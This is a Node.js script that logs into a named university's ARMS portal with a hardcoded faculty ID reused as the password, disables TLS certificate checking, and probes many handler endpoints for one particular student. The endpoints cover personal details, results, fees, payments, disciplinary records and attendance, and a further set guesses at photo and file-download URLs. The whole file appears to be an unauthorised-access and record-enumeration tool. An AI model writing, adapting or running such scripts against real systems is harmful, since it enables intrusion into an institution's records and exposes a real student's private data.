const axios = require('axios');
const cheerio = require('cheerio');
const https = require('https');

const ARMS_BASE = 'https://arms.sse.saveetha.com';
const LOGIN_URL = ARMS_BASE + '/Login.aspx';
const FACULTY_ID = '20675';
const FACULTY_PASS = '20675';
const REG = '192412341';
const STUDENT_ID = '17762';

const agent = new https.Agent({ rejectUnauthorized: false });
const client = axios.create({ httpsAgent: agent, maxRedirects: 5, timeout: 30000, headers: { 'User-Agent': 'Mozilla/5.0', 'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8' } });

function grabCookies(resp, jar) {
  const raw = resp.headers['set-cookie'];
  if (!raw) return jar;
  for (const c of raw) {
    const pair = c.split(';')[0];
    const idx = pair.indexOf('=');
    if (idx === -1) continue;
    const key = pair.substring(0, idx);
    const val = pair.substring(idx + 1);
    jar = jar.split('; ').filter(x => !x.startsWith(key + '=')).join('; ');
    if (jar) jar += '; ';
    jar += key + '=' + val;
  }
  return jar;
}

function getHiddenFields(html) {
  const $ = cheerio.load(html);
  const h = {};
  $('input[type="hidden"]').each((_, el) => {
    const name = $(el).attr('name');
    if (name) h[name] = $(el).attr('value') || '';
  });
  return h;
}

async function postForm(url, data, cookieJar, referer) {
  const res = await client.post(url, new URLSearchParams(data).toString(), {
    headers: { 'Content-Type': 'application/x-www-form-urlencoded', Cookie: cookieJar, Referer: referer, Origin: ARMS_BASE },
    maxRedirects: 5,
    validateStatus: () => true
  });
  return res;
}

async function fetchUrl(url, cookieJar, referer) {
  return client.get(url, { headers: { Cookie: cookieJar, Referer: referer }, validateStatus: () => true });
}

function safeLog(label, value) {
  console.log('===', label, '===');
  if (typeof value === 'object') {
    console.log(JSON.stringify(value, null, 2));
  } else {
    console.log(value);
  }
}

async function main() {
  let cookies = '';
  const loginPage = await fetchUrl(LOGIN_URL, cookies, ARMS_BASE);
  cookies = grabCookies(loginPage, cookies);
  const hidden = getHiddenFields(loginPage.data);
  safeLog('login hidden sample', Object.keys(hidden).slice(0, 20));
  const form = { ...hidden, txtusername: FACULTY_ID, txtpassword: FACULTY_PASS, btnlogin: 'Login', 'btnlogin.x': '0', 'btnlogin.y': '0' };
  const loginResp = await postForm(LOGIN_URL, form, cookies, LOGIN_URL);
  cookies = grabCookies(loginResp, cookies);
  console.log('login status', loginResp.status);
  const body = String(loginResp.data);
  console.log('login body title', cheerio.load(body)('title').text());
  console.log('login body contains invalid', body.toLowerCase().includes('invalid') || body.toLowerCase().includes('error'));
  const student360Url = ARMS_BASE + '/FacultyPortal/Student360View.aspx';
  const s360 = await fetchUrl(student360Url, cookies, LOGIN_URL);
  cookies = grabCookies(s360, cookies);
  console.log('student360 status', s360.status);
  const s360body = String(s360.data);
  console.log('student360 title', cheerio.load(s360body)('title').text());
  console.log('student360 hidden count', cheerio.load(s360body)('input[type="hidden"]').length);
  const $ = cheerio.load(s360body);
  const imgs = [];
  $('img').each((_, el) => { const src = $(el).attr('src') || $(el).attr('data-src') || $(el).attr('data-original') || ''; if (src) imgs.push(src); });
  console.log('imgs', imgs.slice(0, 20));
  const pattern = /\b(?:StudentPhoto|Photo|Handler|Upload|Digital|Profile|Image)[^"'\s>]*\.(?:ashx|jpg|jpeg|png|gif|bmp|webp)/gi;
  const matches = [...new Set((s360body.match(pattern) || []))];
  console.log('matches', matches.slice(0, 80));
  const lookupUrl = ARMS_BASE + '/Handler/Student.ashx?Page=StudentView&Mode=GETALLRECORDREGNOLIBS&Id=' + encodeURIComponent(REG);
  const lookup = await fetchUrl(lookupUrl, cookies, student360Url);
  console.log('lookup status', lookup.status);
  safeLog('lookup headers', lookup.headers);
  let lookupData = lookup.data;
  if (typeof lookupData === 'string') {
    try { lookupData = JSON.parse(lookupData); } catch (e) { console.log('lookup JSON parse fail', e.message); }
  }
  safeLog('lookup data type', typeof lookupData);
  if (typeof lookupData === 'object') {
    safeLog('lookup keys', Object.keys(lookupData).slice(0, 50));
    if (lookupData.Table) safeLog('lookup first row', lookupData.Table[0]);
  } else {
    console.log('lookup raw text', String(lookup.data).slice(0, 200));
  }

  const endpoints = [
    '/Handler/Administration.ashx?Page=PrincDashInstitute&Mode=StudentDetailsById&Id=' + STUDENT_ID,
    '/Handler/Administration.ashx?Page=PRINCGETENROLLCOURSE&Mode=GETENROLLCOURSE&Id=' + STUDENT_ID,
    '/Handler/Administration.ashx?Page=PRINCGETENROLLCOURSE&Mode=GETRESULT&Id=' + STUDENT_ID,
    '/Handler/Parents.ashx?Page=StudentDetails&Mode=Paymentlist&StudentId=' + STUDENT_ID,
    '/Handler/Administration.ashx?Page=FeeDetails&Mode=GETFEE&StudentId=' + STUDENT_ID,
    '/Handler/Parents.ashx?Page=StudentDetails&Mode=Disciplinary&StudentId=' + STUDENT_ID,
    '/Handler/Datafile.ashx?Page=PrincDatacenterDetailsStudent&Mode=DATACENTERDETAILSTU&Id=' + STUDENT_ID,
    '/Handler/Student.ashx?Page=StudentView&Mode=GETATTENDANCE&Id=' + STUDENT_ID,
    '/Handler/Student.ashx?Page=AttendanceView&Mode=GETDATA&Id=' + STUDENT_ID,
    '/Handler/Student.ashx?Page=AttendanceView&Mode=GETALLRECORD&Id=' + STUDENT_ID,
    '/Handler/Faculty.ashx?Page=Attendance&Mode=GETDATA&StudentId=' + STUDENT_ID,
    '/Handler/Faculty.ashx?Page=Attendance&Mode=GETALLRECORD&StudentId=' + STUDENT_ID,
    '/Handler/Faculty.ashx?Page=Student360View&Mode=GETATTENDANCE&StudentId=' + STUDENT_ID,
    '/Handler/Faculty.ashx?Page=Student360View&Mode=GETATTENDANCESUMMARY&StudentId=' + STUDENT_ID,
    '/Handler/Datafile.ashx?Page=PrincDatacenterDetailsStudent&Mode=GETATTENDANCE&Id=' + STUDENT_ID,
  ];
  for (const endpoint of endpoints) {
    const url = ARMS_BASE + endpoint;
    const res = await fetchUrl(url, cookies, student360Url);
    console.log('ENDPOINT', endpoint, 'status', res.status, 'type', res.headers['content-type']);
    if (res.data) {
      if (typeof res.data === 'string' && res.data.length < 500) {
        console.log('  body snippet:', res.data.slice(0, 300));
      } else if (typeof res.data === 'object') {
        console.log('  object keys', Object.keys(res.data).slice(0, 30));
      } else {
        console.log('  data len', Buffer.from(res.data).length);
      }
    }
  }

  const photoTests = [
    '/Handler/StudentPhoto.ashx?StudentId=' + STUDENT_ID,
    '/Handler/StudentPhoto.ashx?Id=' + STUDENT_ID,
    '/Handler/Photo.ashx?StudentId=' + STUDENT_ID,
    '/Handler/Student.ashx?Page=StudentPhoto&Mode=GETPHOTO&Id=' + STUDENT_ID,
    '/Handler/Datafile.ashx?Page=StudentPhoto&Mode=GETPHOTO&Id=' + STUDENT_ID,
    '/Handler/Student.ashx?Page=StudentPhoto&Mode=GETPHOTO&FileName=',
    '/Handler/Datafile.ashx?Page=FileDownload&Mode=GETFILE&FileName=',
    '/Handler/Student.ashx?Page=StudentPhoto&Mode=GETPHOTO&FileName=stu' + STUDENT_ID + '.jpg'
  ];
  for (const path of photoTests) {
    const url = ARMS_BASE + path;
    const res = await fetchUrl(url, cookies, student360Url);
    console.log('PHOTO', path, 'status', res.status, 'type', res.headers['content-type'], 'len', res.data ? Buffer.byteLength(res.data) : 0);
    if (Buffer.isBuffer(res.data) && res.data.length < 200) {
      console.log('  body snippet', res.data.toString('utf8').slice(0, 300));
    } else if (!Buffer.isBuffer(res.data) && typeof res.data === 'string' && res.data.length < 200) {
      console.log('  body snippet', res.data.slice(0, 300));
    }
  }
}

main().catch(err => console.error(err));
